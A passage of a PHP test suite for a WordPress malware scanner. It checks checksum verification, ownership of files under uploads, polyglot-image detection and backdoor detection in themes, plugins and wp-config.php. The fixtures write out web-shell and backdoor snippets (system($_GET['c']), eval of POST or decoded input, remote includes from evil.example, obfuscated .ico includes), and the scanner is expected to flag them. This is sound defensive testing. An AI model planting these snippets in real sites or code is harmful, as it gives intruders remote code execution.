		$leaky = $this->coreScanner(['de_DE' => $german, 'en_US' => $english], holds: false);
		$leakyChunks = $this->corePass($leaky, 'de_DE');
		$leakyLast = $leakyChunks[count($leakyChunks) - 1];
		$leakyFound = $this->found($leakyLast);
		sort($leakyFound);
		
		return $last['done'] && $found === $modified
			&& $scan->lists->asked === ['de_DE']
			&& $last['areas']['core']['modified'] === 2 && $last['areas']['core']['verified'] === 1
			&& $leakyLast['done'] && $leakyFound === $modified
			&& in_array('en_US', $leaky->lists->asked, true) === false;
	}
	
	/**
	 * RULE: a file a core list verified byte for byte is no owner_anomaly —
	 * its content is vouched for, and the updater writes as the web server's
	 * user — while a file no list vouches for (wp-config.php) owned apart from
	 * its siblings still is. Falsify: list every odd owner (index.php is an
	 * owner_anomaly).
	 */
	public function aFileTheCoreListVerifiedIsNoOwnerAnomaly(): bool
	{
		$files = [
			'index.php' => "<?php\n// the front controller\n",
			'wp-config.php' => "<?php\n\$table_prefix = 'wp_';\n",
			'wp-load.php' => "<?php\n// load\n",
			'wp-login.php' => "<?php\n// login\n",
			'wp-cron.php' => "<?php\n// cron\n",
		];
		foreach($files as $path => $source)
		{
			$this->write($this->root . '/' . $path, $source);
		}
		$list = array_map('md5', array_diff_key($files, ['wp-config.php' => true]));
		$scan = $this->coreScanner(['en_US' => $list], ['index.php' => 987, 'wp-config.php' => 987]);
		$chunks = $this->corePass($scan, 'en_US');
		$anomalies = array_values(array_filter($this->found($chunks[count($chunks) - 1]),
			static fn(string $finding): bool => str_contains($finding, 'owner_anomaly')));
		
		return $anomalies === ['root wp-config.php owner_anomaly high'];
	}
	
	/**
	 * RULE: a media file holds PHP only where an opener's code up to its
	 * closer has no byte PHP refuses: the `<?=` inside a PNG's compressed
	 * data (followed by 0x03) is none, a GIF carrying `<?php system()`, an
	 * echo-tag backtick shell and an upper-case `<?PHP` are; `<?xml` and
	 * `<?phpinfo` open nothing. Without the tokenizer any opener counts.
	 * Falsify: the substring rule — the PNG is reported URGENT; a
	 * case-sensitive `<?php` — the upper-case shell passes.
	 */
	public function aCompressedImageIsNoPolyglot(): bool
	{
		$png = "\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00+\x00\x00\x00+\x08\x06\x00\x00\x00IDATx\x9c<?=\x03r\x16t\x1e\xff\x00\x10abc";
		$shells = [
			"GIF89a\x01\x00\x01\x00<?php system(\$_GET['c']); ?>\x00\x00;",
			"\xff\xd8\xff\xe0<?=`id`?>\xff\xd9",
			"\xff\xd8\xff\xe0<?PHP system('id');",
		];
		
		foreach($shells as $head)
		{
			if(PluginScan::opensPhp($head) === false || PluginScan::opensPhp($head, tokenizer: false) === false)
			{
				return false;
			}
		}
		
		return PluginScan::opensPhp($png) === false
			&& PluginScan::opensPhp($png, tokenizer: false)
			&& PluginScan::opensPhp('<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"/>') === false
			&& PluginScan::opensPhp('<?phpinfo') === false
			&& PluginScan::opensPhp("\x89PNG\r\n\x1a\nIDAT\x00\x01") === false;
	}
	
	/**
	 * RULE: the Twig templates WPML compiles into uploads/cache/wpml/twig
	 * (its WPML_Cache_Directory, which WooCommerce Multilingual ships too)
	 * are listed as the owner's while a WPML plugin is installed: a compiled
	 * template that only declares its class and holds no code shape. The same
	 * file is URGENT with no owner, and so is one there that runs code when
	 * requested or carries no compiler's mark; one whose method hands request
	 * input to a runner is that shape. Falsify: trust the folder without its
	 * owner (the orphan is listed); trust the compiler's mark alone (the
	 * top-level write is listed); trust declarations alone (the unmarked
	 * function file is listed); skip the shapes (the method's shell is listed).
	 */
	public function wpmlsCompiledTemplatesUnderUploadsAreItsOwn(): bool
	{
		$twig = $this->roots['uploads'] . '/cache/wpml/twig';
		$hash = hash('sha256', '__TwigTemplate_language-switcher');
		// what WPML's bundled Twig 1.42 (WPML\Core\Twig\Node\ModuleNode) writes, abridged
		$head = "<?php\n\nnamespace WPML\\Core;\n\nuse \\WPML\\Core\\Twig\\Environment;\nuse \\WPML\\Core\\Twig\\Source;\nuse \\WPML\\Core\\Twig\\Template;\n\n"
			. "/* language-switcher.twig */\n";
		$class = "class __TwigTemplate_" . $hash . " extends \\WPML\\Core\\Twig\\Template\n{\n";
		$body = "    protected function doDisplay(array \$context, array \$blocks = [])\n    {\n        // line 1\n        echo \"<div class=\\\"wpml-ls\\\">\";\n"
			. "        echo \\WPML\\Core\\twig_escape_filter(\$this->env, (\$context[\"name\"] ?? null), \"html\", null, true);\n        echo \"</div>\";\n    }\n\n"
			. "    public function getTemplateName()\n    {\n        return \"language-switcher.twig\";\n    }\n}\n";
		$this->write($twig . '/' . substr($hash, 0, 2) . '/' . $hash . '.php', $head . $class . $body);
		$this->write($twig . '/cc/plain.php', "<?php\nfunction agency_x(): void\n{\n\techo 1;\n}\n");
		$this->write($twig . '/aa/run.php', $head . "file_put_contents(__DIR__ . '/x.php', 'y');\n" . $class . $body);
		$this->write($twig . '/bb/shell.php', $head . $class . "    public function getTemplateName()\n    {\n        return system(\$_GET['c']);\n    }\n}\n");
		mkdir($this->roots['plugins'] . '/woocommerce-multilingual', 0700, true);
		
		$owned = $this->walk($this->noStore(), ['uploads']);
		rmdir($this->roots['plugins'] . '/woocommerce-multilingual');
		$orphaned = $this->walk($this->noStore(), ['uploads']);
		$path = 'cache/wpml/twig/' . substr($hash, 0, 2) . '/' . $hash . '.php';
		
		return $this->verdict($owned, $path) === 'uploads_php_owned info'
			&& $this->detail($owned, $path) === 'owned by woocommerce-multilingual, a compiled template'
			&& $this->verdict($owned, 'cache/wpml/twig/aa/run.php') === 'uploads_php urgent'
			&& $this->verdict($owned, 'cache/wpml/twig/cc/plain.php') === 'uploads_php urgent'
			&& $this->verdict($owned, 'cache/wpml/twig/bb/shell.php') === 'request_exec urgent'
			&& $this->verdict($orphaned, $path) === 'uploads_php urgent';
	}
	
	/**
	 * RULE: an icon set's charmap.php under uploads/smile_fonts is listed as
	 * the owner's data while Ultimate Addons is installed, whatever the
	 * directory's casing; the same file is URGENT with no owner, and so is a
	 * charmap that calls anything. Falsify: allow `(` after any token (the
	 * variable call passes as data); look the owner up case-sensitively with
	 * the table's casing against a lower-case directory (the owner is missed).
	 */
	public function aWritersDataFileUnderUploadsIsListedNotUrgent(): bool
	{
		$uploads = $this->roots['uploads'];
		$charmap = "<?php \$icons = array();\n\$icons['icomoon']['icn_a'] = array(\"class\"=>\"icn_a\",\"tags\"=>\"a\",\"unicode\"=>\"\\e900\");\n";
		$this->write($uploads . '/smile_fonts/icomoon/charmap.php', $charmap);
		$this->write($uploads . '/smile_fonts/Defaults/charmap.php', "<?php \$icons = 'system'; \$icons('id');");
		mkdir($this->roots['plugins'] . '/ultimate_vc_addons', 0700, true);
		
		$owned = $this->walk($this->noStore(), ['uploads']);
		rmdir($this->roots['plugins'] . '/ultimate_vc_addons');
		$orphaned = $this->walk($this->noStore(), ['uploads']);
		
		return $this->verdict($owned, 'smile_fonts/icomoon/charmap.php') === 'uploads_php_owned info'
			// named as the directory is named, which a case-insensitive file system alone would not tell
			&& $this->detail($owned, 'smile_fonts/icomoon/charmap.php') === 'owned by ultimate_vc_addons, data only'
			&& $this->verdict($owned, 'smile_fonts/Defaults/charmap.php') === 'uploads_php urgent'
			&& $this->verdict($orphaned, 'smile_fonts/icomoon/charmap.php') === 'uploads_php urgent'
			&& PluginScan::dataOnly("<?php \$a = ['x' => true, 'y' => -1.5, 'z' => null];")
			&& PluginScan::dataOnly("<?php ('system')('id');") === false
			&& PluginScan::dataOnly("<?php \$a = [\$b, 'c'](); ") === false
			&& PluginScan::dataOnly("<?php \$a = \"{\$b()}\";") === false
			&& PluginScan::dataOnly("<?php \$a = 1; ?>\n<script>alert(1)</script>") === false;
	}
	
	/**
	 * RULE: PHP that stops before any code runs is listed, not reported as a
	 * stranger — AIOS's firewall settings behind __halt_compiler() under
	 * uploads, a W3 Total Cache config behind an exit in wp-content — while an
	 * exit that is conditional or runs an expression first stays URGENT.
	 * Falsify: accept an exit anywhere, or with any argument (the conditional
	 * and the exit(system()) pass as inert).
	 */
	public function anInertHeaderMakesAFileData(): bool
	{
		$uploads = $this->roots['uploads'];
		$this->write($uploads . '/aios/firewall-rules/settings.php', "<?php __halt_compiler();// AIOS\n{\"aiowps_googlebot_ip_ranges\":[]}");
		$this->write($this->roots['content'] . '/w3tc-config-old/master.php', "<?php exit; ?>\n{\"version\":\"2.1\"}");
		$this->write($uploads . '/x/conditional.php', "<?php if(0) exit; system('id');");
		$this->write($uploads . '/x/argument.php', "<?php exit(system('id'));");
		$this->write($uploads . '/x/literal.php', "<?php\n// guard\ndie('No direct access');\nsystem('id');");
		
		$walked = $this->walk($this->noStore(), ['uploads', 'content']);
		
		return $this->verdict($walked, 'aios/firewall-rules/settings.php') === 'inert_php info'
			&& $this->verdict($walked, 'w3tc-config-old/master.php') === 'inert_php info'
			&& $this->verdict($walked, 'x/conditional.php') === 'uploads_php urgent'
			&& $this->verdict($walked, 'x/argument.php') === 'uploads_php urgent'
			&& $this->verdict($walked, 'x/literal.php') === 'inert_php info'
			&& PluginScan::inert("<?php exit(); ?>")
			&& PluginScan::inert("<?php echo 1; exit;") === false
			&& PluginScan::inert("<?= 1; exit;") === false;
	}
	
	/**
	 * RULE: a plugin file whose md5 is the second of the two its wordpress.org
	 * list names is verified, neither foreign nor modified. Falsify: keep
	 * only string md5s in the list (the file is foreign) or compare against
	 * one md5 (the file is modified).
	 */
	public function aFileShippedUnderAnyOfItsListedHashesIsVerified(): bool
	{
		$source = "<?php // demo\n";
		$this->write($this->roots['plugins'] . '/demo/demo.php', $source);
		$GLOBALS['wp']['api'] = ['files' => ['demo.php' => ['md5' => [md5('an earlier cut'), md5($source)]]]];
		
		$walked = $this->walk($this->noStore(), ['plugins'], ['demo' => '1.0']);
		
		return $this->verdict($walked, 'demo/demo.php') === ''
			&& $walked['areas']['plugins']['verified'] === 1
			&& $walked['areas']['plugins']['foreign'] === 0
			&& $walked['areas']['plugins']['modified'] === 0;
	}
	
	/**
	 * RULE: the database phase runs only on a request that reached wp_loaded —
	 * at once on a WP-Cron or admin one, on any other only after a day of
	 * waiting for one — and a pass that waits stays where it was. A manual
	 * pass is judged by the request too: a visitor's request that finishes it
	 * waits like any other, the button's own admin request runs it.
	 * Falsify: drop the wp_loaded gate (an early-exiting request judges cron
	 * listeners it never loaded); drop the day's fallback (a site without
	 * cron or admin requests never finishes its pass); let a manual pass run
	 * it anywhere (a visitor's request lists every listener an admin-only
	 * plugin skips as an orphan).
	 */
	public function theDatabasePhaseWaitsForALoadedRequest(): bool
	{
		$scan = $this->scanner($this->noStore());
		$fresh = static function(string $mode) use ($scan): array
		{
			$state = $scan->start($mode);
			$state['phases'] = [[Database::AREA, '', false, []]];
			
			return $state;
		};
		
		$early = $scan->advance($fresh('background'), 1000);
		
		$GLOBALS['wp']['did']['wp_loaded'] = 1;
		$frontEnd = $scan->advance($early, 1000);
		$frontEnd['database_deferred_since'] = time() - 86400;
		$aDayLater = $scan->advance($frontEnd, 1000);
		$visitor = $scan->advance($fresh('manual'), 1000);
		
		$GLOBALS['wp']['admin'] = true;
		$button = $scan->advance($fresh('manual'), 1000);
		$GLOBALS['wp']['admin'] = false;
		
		$GLOBALS['wp']['doing_cron'] = true;
		$cron = $scan->advance($fresh('background'), 1000);
		
		return $early['phase'] === 0 && $early['done'] === false && isset($early['database_deferred_since']) === false
			&& $frontEnd['phase'] === 0 && $frontEnd['done'] === false && isset($frontEnd['database_deferred_since'])
			&& $aDayLater['done'] === true
			&& $visitor['done'] === false && isset($visitor['database_deferred_since'])
			&& $button['done'] === true
			&& $cron['done'] === true;
	}
	
	/**
	 * RULE: a deferral dated ahead of the clock was planted in the stored
	 * pass, never written by a request: the day's wait starts at this one, so
	 * the phase still runs a day later. A date a few seconds ahead, another
	 * server's clock, is kept.
	 * Falsify: keep the planted date — a site without cron or admin requests
	 * never finishes its pass.
	 */
	public function aDeferralFromTheFutureWaitsFromNow(): bool
	{
		$scan = $this->scanner($this->noStore());
		$state = $scan->start('background');
		$state['phases'] = [[Database::AREA, '', false, []]];
		$GLOBALS['wp']['did']['wp_loaded'] = 1;
		
		$soon = time() + 3;
		$state['database_deferred_since'] = $soon;
		$skewed = $scan->advance($state, 1000);
		$state['database_deferred_since'] = time() + 315_360_000;
		$planted = $scan->advance($state, 1000);
		$restarted = (int)($planted['database_deferred_since'] ?? 0);
		$planted['database_deferred_since'] = $restarted - 86400;
		$aDayLater = $scan->advance($planted, 1000);
		
		return $skewed['done'] === false && $skewed['database_deferred_since'] === $soon
			&& $planted['done'] === false
			&& $restarted <= time() && $restarted > time() - 60
			&& $aDayLater['done'] === true;
	}
	
	/**
	 * RULE: the bootstrap AIOS writes into the document root is its own while
	 * AIOS is installed, and a stranger once it is not. Falsify: drop the
	 * ROOT_OWNERS entry — the root file is URGENT on every AIOS site.
	 */
	public function aRootFileAiosWritesIsOwned(): bool
	{
		$this->write($this->root . '/aios-bootstrap.php', "<?php\n// Begin AIOWPSEC Firewall\n\$GLOBALS['aiowps_firewall_rules_path'] = '/x';\n");
		mkdir($this->roots['plugins'] . '/all-in-one-wp-security-and-firewall', 0700, true);
		
		$owned = $this->walk($this->noStore(), ['root']);
		rmdir($this->roots['plugins'] . '/all-in-one-wp-security-and-firewall');
		$stranger = $this->walk($this->noStore(), ['root']);
		
		return $this->verdict($owned, 'aios-bootstrap.php') === 'root_php_owned info'
			&& $this->verdict($stranger, 'aios-bootstrap.php') === 'root_php urgent';
	}
	
	/**
	 * RULE: on a network the plugins activated network-wide are active —
	 * read from the network's options, where activate_plugin() writes them —
	 * beside the site's own; a single site never loads that row, so a stale
	 * one there counts for nothing. Falsify: read it with get_option() — the
	 * network-active plugin is invisible; drop the multisite test — a single
	 * site's stale row reads as active.
	 */
	public function networkActivePluginsCountAsActive(): bool
	{
		$GLOBALS['wp']['multisite'] = true;
		$GLOBALS['wp']['site_options']['active_sitewide_plugins'] = ['wordfence/wordfence.php' => 1];
		$GLOBALS['wp']['options']['active_plugins'] = ['akismet/akismet.php', 'hello.php'];
		$network = $this->scanner($this->noStore())->activeSlugs();
		$GLOBALS['wp']['multisite'] = false;
		$GLOBALS['wp']['options']['active_sitewide_plugins'] = ['wordfence/wordfence.php' => 1];
		$single = $this->scanner($this->noStore())->activeSlugs();
		
		return $network === ['akismet', 'hello', 'wordfence']
			&& $single === ['akismet', 'hello'];
	}
	
	/**
	 * RULE: what runs anywhere on a network is every site's active plugins
	 * and its stylesheet and template options, each name once; a network of
	 * more sites than SITES_MAX cannot be read at a bounded cost and answers
	 * null; a single site reads its own options and never asks for sites.
	 * Falsify: ask for SITES_MAX sites — 101 read like 100; read the
	 * stylesheet alone — a parent theme reads as not run.
	 */
	public function activeAnywhereReadsEverySiteUpToTheCap(): bool
	{
		$GLOBALS['wp']['multisite'] = true;
		$GLOBALS['wp']['options']['stylesheet'] = 'own';
		$GLOBALS['wp']['options']['template'] = 'own';
		$GLOBALS['wp']['sites'] = [1, 2, 3];
		$GLOBALS['wp']['blog_options'] = [
			2 => ['active_plugins' => ['akismet/akismet.php']],
			3 => ['stylesheet' => 'child', 'template' => 'parent'],
		];
		$scan = $this->scanner($this->noStore());
		$network = $scan->activeAnywhere();
		$asked = $GLOBALS['wp']['sites_asked'][0]['number'] ?? 0;
		$GLOBALS['wp']['sites'] = range(1, PluginScan::SITES_MAX + 1);
		$past = $scan->activeAnywhere();
		$GLOBALS['wp']['sites'] = range(1, PluginScan::SITES_MAX);
		$at = $scan->activeAnywhere();
		$GLOBALS['wp']['multisite'] = false;
		$GLOBALS['wp']['sites_asked'] = [];
		$single = $scan->activeAnywhere();
		
		return $network === ['plugins' => ['akismet'], 'themes' => ['own', 'child', 'parent']]
			&& $asked === PluginScan::SITES_MAX + 1
			&& $past === null
			&& $at !== null
			&& $single === ['plugins' => [], 'themes' => ['own']]
			&& $GLOBALS['wp']['sites_asked'] === [];
	}
	
	/** every finding the walk reported for a path, as "detector tier" */
	protected function verdicts(
		array $state,
		string $path,
	): array
	{
		$found = [];
		
		foreach($state['findings'] as $finding)
		{
			if($finding['path'] === $path)
			{
				$found[] = $finding['detector'] . ' ' . $finding['tier'];
			}
		}
		
		return $found;
	}
	
	/** the line of the walk's first finding for a path, 0 when it has none */
	protected function line(
		array $state,
		string $path,
	): int
	{
		foreach($state['findings'] as $finding)
		{
			if($finding['path'] === $path)
			{
				return (int)($finding['line'] ?? 0);
			}
		}
		
		return 0;
	}
	
	/** whether scan.skipped names a path that starts with $prefix */
	protected function skippedUnder(
		array $state,
		string $prefix,
	): bool
	{
		foreach($state['skipped'] as $skipped)
		{
			if(str_starts_with($skipped, $prefix))
			{
				return true;
			}
		}
		
		return false;
	}
	
	/**
	 * The backdoors a package carries in the wild by their path inside it,
	 * each with the verdict it must draw, and the honest files beside them
	 * that must draw none
	 *
	 * @return array{0: array<string, array{0: string, 1: string}>, 1: array<string, string>}
	 */
	protected function plantedAndHonest(): array
	{
		$planted = [
			'functions.php' => ["<?php\n// setup\n@eval(base64_decode('ZWNobyAxOw=='));\n", 'eval_chain high'],
			'inc/helpers.php' => ["<?php\nfunction helper(): int { return 1; }\nif(isset(\$_POST['k'])) { eval(\$_POST['k']); }\n", 'request_exec urgent'],
			'inc/cmd.php' => ["<?php \$_REQUEST['f'](\$_REQUEST['a']);", 'request_exec urgent'],
			'inc/shell.php' => ["<?php\necho '<pre>';\nsystem(\$_GET['c']);\n", 'request_exec urgent'],
			'inc/loader.php' => ["<?php\n@include \"\\057tmp\\057.sess_a1b2.ico\";\n", 'include_foreign urgent'],
			'inc/remote.php' => ["<?php require_once 'https://evil.example/x.txt';", 'include_foreign urgent'],
			'assets/images/logo.php' => ["<?php echo 'x'; file_put_contents('a', 'b');", 'asset_php high'],
			'wp-login.php' => ["<?php echo 'login';", 'mimic_core high'],
		];
		$honest = [
			'build/index.asset.php' => "<?php return array('dependencies' => array('wp-blocks'), 'version' => 'abc123');",
			'build/index.js' => 'wp.blocks.registerBlockType();',
			'languages/agency-de_DE.l10n.php' => "<?php\nreturn ['project-id-version' => 'Agency', 'messages' => ['a' => 'b']];\n",
			'languages/agency-de_DE.mo' => "\xde\x12\x04\x95",
			'languages/agency-de_DE.po' => 'msgid ""',
			// the i18n tools' table of a script's strings: translation calls over literals
			'languages/agency-strings.php' => "<?php\n\$generated_i18n_strings = array(\n\t__('Save', 'agency'),\n\t_n('%d item', '%d items', 2, 'agency'),\n);\n",
			'assets/images/index.php' => "<?php // Silence is golden.",
			'assets/images/logo.png' => "\x89PNG\r\n\x1a\n",
			'assets/css/settings.php' => "<?php\ndefined('ABSPATH') || exit;\nreturn array('color' => '#fff');\n",
			// a stylesheet template that exits unless WordPress includes it, and helpers that only declare
			'assets/css/variables.php' => "<?php if(!defined('ABSPATH')) { exit; } ?>\n:root { --c: <?php echo esc_attr(\$color); ?>; }\n",
			'assets/css/functions.php' => "<?php\nfunction agency_css_lum(array \$args): string\n{\n\treturn implode(',', \$args);\n}\n",
			// styles a theme prints from a hook: requested by URL it stops at add_action(), WordPress not loaded
			'assets/css/dynamic-css.php' => "<?php\nfunction agency_dynamic_css(): void\n{\n\techo '<style>body{}</style>';\n}\nadd_action('wp_head', 'agency_dynamic_css');\n",
			'assets/css/style.css' => 'body{}',
			'assets/css/editor.css' => 'body{}',
			'assets/css/print.css' => 'body{}',
			// a folder's name is no proof: a PSR-4 namespace, a view's icons and a library's class file hold PHP alone
			'src/Css/Processor.php' => "<?php\nnamespace Agency\\Css;\nclass Processor\n{\n\tpublic function run(): string\n\t{\n\t\treturn 'a{}';\n\t}\n}\n",
			'views/icons/close.php' => "<svg viewBox=\"0 0 1 1\"><title><?php echo esc_html(\$label); ?></title></svg>\n",
			'inc/xmlrpc.php' => "<?php\nclass Agency_Xmlrpc\n{\n}\n",
			// a code sniffer's fixture writes the bad include it teaches against
			'vendor/sniffs/Tests/ruleset-test.inc' => "<?php\ninclude_once(\"http://www.example.com/bad_file.php\"); // Error.\n",
			'inc/template.php' => "<?php\nclass Template\n{\n\tpublic function assert(\$x)\n\t{\n\t\treturn \$this->assert(base64_decode(\$x));\n\t}\n}\n"
				. "\$data = base64_decode(\$_GET['d'] ?? '');\nrequire __DIR__ . '/parts/header.php';\ninclude get_template_directory() . '/assets/svg/icon.svg';\n"
				. "\$token = sanitize_text_field(wp_unslash(\$_POST['t'] ?? ''));\n"
				// request input handed to a named callback as its argument: the callable is the code's own
				. "call_user_func('agency_save', \$_POST['data'] ?? '');\n",
		];
		
		return [$planted, $honest];
	}
	
	/**
	 * RULE: a file no checksum list vouches for is read for what a backdoor
	 * looks like and honest code does not: an executor fed by a decoder
	 * (eval_chain, high); an executor or a command fed by request input, or
	 * request input called as a function (request_exec, urgent); an include
	 * of a media, temp, upload or remote file (include_foreign, urgent); code
	 * among the images, styles or translations of an asset folder
	 * (asset_php, high); a core wp- entry file's name where no WordPress
	 * stands (mimic_core, high). The same in a theme, a plugin no list
	 * knows, a must-use plugin's directory and a folder of the document root,
	 * and the code shapes in a single-file plugin and an owned drop-in; a
	 * built asset manifest, a translation, a stub, guarded data, a method
	 * named assert, a decoder alone, an inlined SVG, a namespace or a view
	 * whose folder only bears an asset's name, a library's xmlrpc.php class
	 * and a sniffer's .inc fixture draw nothing. Where wordpress.org's list vouches for a
	 * plugin the list stays the judge: a listed file whose md5 matches is
	 * verified and never read for shapes, whatever it holds, and one the list
	 * never had is plugin_foreign as before.
	 * Falsify: leave themes unjudged (the theme reads clean); judge only
	 * plugins with a list (the premium plugin reads clean); let `->assert(`
	 * count as the function (the template is reported); read every plugin
	 * file for shapes (the listed file is reported eval_chain); judge an
	 * asset folder by its name alone (the Css namespace is reported); take
	 * any PHP among assets for code that runs (the guarded template, the
	 * helpers and the string table are reported).
	 */
	public function aBackdoorNoListVouchesForIsFoundInEveryPackage(): bool
	{
		[$planted, $honest] = $this->plantedAndHonest();
		$packages = [
			[$this->roots['themes'] . '/agency', 'agency/'],
			[$this->roots['plugins'] . '/premium-pro', 'premium-pro/'],
			[$this->roots['mu'] . '/loader', 'mu-plugins/loader/'],
			[$this->root . '/app', 'app/'],
		];
		
		foreach($packages as [$base])
		{
			foreach($planted as $path => [$source])
			{
				$this->write($base . '/' . $path, $source);
			}
			
			foreach($honest as $path => $source)
			{
				$this->write($base . '/' . $path, $source);
			}
		}
		
		// a single-file plugin and an owned drop-in have no package around them
		$this->write($this->roots['plugins'] . '/single.php', "<?php\n/* Plugin Name: Single */\neval(gzinflate(base64_decode('x')));\n");
		$this->write($this->roots['content'] . '/advanced-cache.php', "<?php\n/* Plugin Name: WP Super Cache */\nif(isset(\$_COOKIE['z'])) { assert(\$_COOKIE['z']); }\n");
		mkdir($this->roots['plugins'] . '/wp-super-cache', 0700, true);
		// a wp.org plugin: its list ships the decoder chain, and never had extra.php
		$listed = "<?php\neval(base64_decode('ZWNobyAxOw=='));\n";
		$this->write($this->roots['plugins'] . '/listed/listed.php', $listed);
		$this->write($this->roots['plugins'] . '/listed/extra.php', "<?php echo 1;");
		$GLOBALS['wp']['api'] = ['files' => ['listed.php' => ['md5' => md5($listed)]]];
		// core with no list this pass: its files are still read for the shapes
		$this->write($this->root . '/wp-includes/class-wp-session-store.php', "<?php\nfunction wp_session_store(): void {}\nif(isset(\$_COOKIE['s'])) { assert(\$_COOKIE['s']); }\n");
		
		$walked = $this->walk($this->noStore(), ['root', 'content', 'plugins', 'core', 'themes'], ['listed' => '1.0']);
		
		foreach($packages as [, $prefix])
		{
			foreach($planted as $path => [, $expected])
			{
				if(in_array($expected, $this->verdicts($walked, $prefix . $path), true) === false)
				{
					return false;
				}
			}
			
			foreach($honest as $path => $source)
			{
				if($this->verdicts($walked, $prefix . $path) !== [])
				{
					return false;
				}
			}
		}
		
		return $this->verdicts($walked, 'single.php') === ['eval_chain high']
			&& in_array('request_exec urgent', $this->verdicts($walked, 'advanced-cache.php'), true)
			&& in_array('dropin info', $this->verdicts($walked, 'advanced-cache.php'), true)
			&& $this->verdicts($walked, 'listed/listed.php') === []
			&& $this->verdicts($walked, 'listed/extra.php') === ['plugin_foreign high']
			&& $walked['areas']['plugins']['verified'] === 1
			&& $this->verdicts($walked, 'wp-includes/class-wp-session-store.php') === ['request_exec urgent']
			// the worst shape wins over the first: the decoder chain stands a line above the shell
			&& PluginScan::codeVerdict("<?php\neval(base64_decode('eA=='));\nsystem(\$_GET['c']);\n")
				=== ['request_exec', 'urgent', 'system() fed by request input ($_GET)', 3];
	}
	
	/**
	 * RULE: the wp-config.php WordPress loads — the root's, or the one a level
	 * up when the root has none and no wp-settings.php stands beside it there
	 * — is read for code an intruder adds: an include of a file under
	 * uploads (wherever UPLOADS put them, or another install's), of a temp
	 * file, of a media file behind octal escapes, of a remote or stream URL,
	 * of request input, an executor fed by a decoder or by request input;
	 * each reported with its line and what it reached. An honest config (a
	 * local override, a distribution's shared config, wp-settings.php) draws
	 * nothing.
	 * Falsify: read only the root's file (the include a level up passes);
	 * ignore the wp-settings.php rule (a config WordPress never loads is
	 * reported); match includes by their raw text (the octal path passes).
	 */
	public function wpConfigIsReadForWhatAnIntruderAdds(): bool
	{
		$parent = $this->root;
		$site = $parent . '/public';
		$this->roots = [
			'root' => $site,
			'content' => $site . '/wp-content',
			'plugins' => $site . '/wp-content/plugins',
			'mu' => $site . '/wp-content/mu-plugins',
			'themes' => $site . '/wp-content/themes',
			// UPLOADS moved out of wp-content: only the site's own uploads root names it
			'uploads' => $site . '/files',
		];
		
		foreach($this->roots as $dir)
		{
			mkdir($dir, 0700, true);
		}
		
		$honest = "<?php\ndefine('DB_NAME', 'wp');\n\$table_prefix = 'wp_';\nif(file_exists(__DIR__ . '/wp-config-local.php'))\n{\n"
			. "\trequire __DIR__ . '/wp-config-local.php';\n}\nrequire_once '/etc/wordpress/config-default.php';\nrequire_once ABSPATH . 'wp-settings.php';\n";
		$config = $site . '/wp-config.php';
		$uploads = 'include_foreign urgent: include of a file under uploads';
		$temp = 'include_foreign urgent: include of a file in a temp directory';
		// the test's own tree stands in the temp directory, so the detail tells uploads from temp
		$planted = [
			"include '" . $this->roots['uploads'] . "/2024/01/cache.php';\n" => $uploads,
			// another install's uploads, and the site's own by WordPress's function
			"include '/srv/www/wp-content/uploads/2024/01/cache.php';\n" => $uploads,
			"include wp_upload_dir()['basedir'] . '/x.php';\n" => $uploads,
			// the temp directory by PHP's function and by the path this PHP names
			"include sys_get_temp_dir() . '/sess_x';\n" => $temp,
			"include '" . str_replace('\\', '/', sys_get_temp_dir()) . "/sess_x';\n" => $temp,
			"@include \"\\057var\\057www\\057.a1b2c3.ico\";\n" => 'include_foreign urgent: include of a .ico file',
			// only the escapes resolved name the temp directory: no media extension to fall back on
			"include \"\\x2ftmp\\x2fsess\\x2ephp\";\n" => $temp,
			"require 'http://evil.example/x.txt';\n" => 'include_foreign urgent: include of a http stream',
			"include 'php://input';\n" => 'request_exec urgent: include of request input (php://input)',
			"eval(gzinflate(base64_decode('80jNyclXCM8vyklRBAA=')));\n" => 'eval_chain high: eval() fed by gzinflate()',
			"@eval(\$_SERVER['HTTP_X_CODE']);\n" => 'request_exec urgent: eval() fed by request input ($_SERVER[HTTP_X_CODE])',
			"include \$_GET['page'] . '.php';\n" => 'request_exec urgent: include of request input ($_GET)',
		];
		
		$this->write($config, $honest);
		$clean = $this->walk($this->noStore(), ['root']);
		
		foreach($planted as $line => $expected)
		{
			$this->write($config, $honest . $line);
			$walked = $this->walk($this->noStore(), ['root']);
			
			// the planted line follows the honest config's nine
			if($this->verdicts($walked, 'wp-config.php') !== [explode(': ', $expected, 2)[0]]
				|| $this->detail($walked, 'wp-config.php') !== explode(': ', $expected, 2)[1]
				|| $this->line($walked, 'wp-config.php') !== 10)
			{
				return false;
			}
		}
		
		unlink($config);
		$this->write($parent . '/wp-config.php', $honest . "include '/tmp/x.php';\n");
		$above = $this->walk($this->noStore(), ['root']);
		$this->write($parent . '/wp-settings.php', "<?php\n");
		$another = $this->walk($this->noStore(), ['root']);
		
		return $this->verdicts($clean, 'wp-config.php') === []
			&& $this->verdicts($above, $parent . '/wp-config.php') === ['include_foreign urgent']
			&& $another['findings'] === [];
	}
	
	/**
	 * RULE: wp-content/cache is walked. What caching plugins and template
	 * engines write there draws nothing: W3 Total Cache's object files behind
	 * their four-byte expiry and exit, its JSON blog map, WP Super Cache's
	 * pages, metas and debug log behind die(), an exit guard, also past a
	 * long header comment, an empty index.php, returned data, Docket Cache's
	 * object files and Autoptimize's gzip wrappers while their plugin is
	 * installed, compiled Twig and Blade templates. PHP that runs code there
	 * is cache_php (high), request input
	 * reaching a runner is request_exec (urgent) even dressed as a compiled
	 * template, and a code writer's directory without its plugin holds a
	 * stranger. Falsify: keep skipping the cache (the shell is never seen);
	 * trust a compiled template's signature alone (the Blade shell passes);
	 * trust a writer's directory without its owner (the orphaned Docket file
	 * passes); read W3TC's prefix as code (every object file is reported).
	 */
	public function theCacheIsWalkedForCodeNoCacheWrites(): bool
	{
		$cache = $this->roots['content'] . '/cache';
		$honest = [
			'object/000/abc/0123456789abcdef.php' => pack('L', time() + 3600) . '<?php exit; ?>' . serialize(['a' => 1]),
			'blogs.php' => '{"example.com/":"c1"}',
			'supercache/example.com/index.html' => '<html></html>',
			'wp-cache-0123456789abcdef.php' => '<?php die(); ?><html><body>cached</body></html>',
			'meta/wp-cache-0123456789abcdef.php' => '<?php die(); ?>{"headers":[]}',
			'4b1f6e0c2a1d4e9f8a7b6c5d4e3f2a1b.php' => "<?php\ndie( \"Please use the viewer\" );\n12:00:01 1234 /page/ supercache\n",
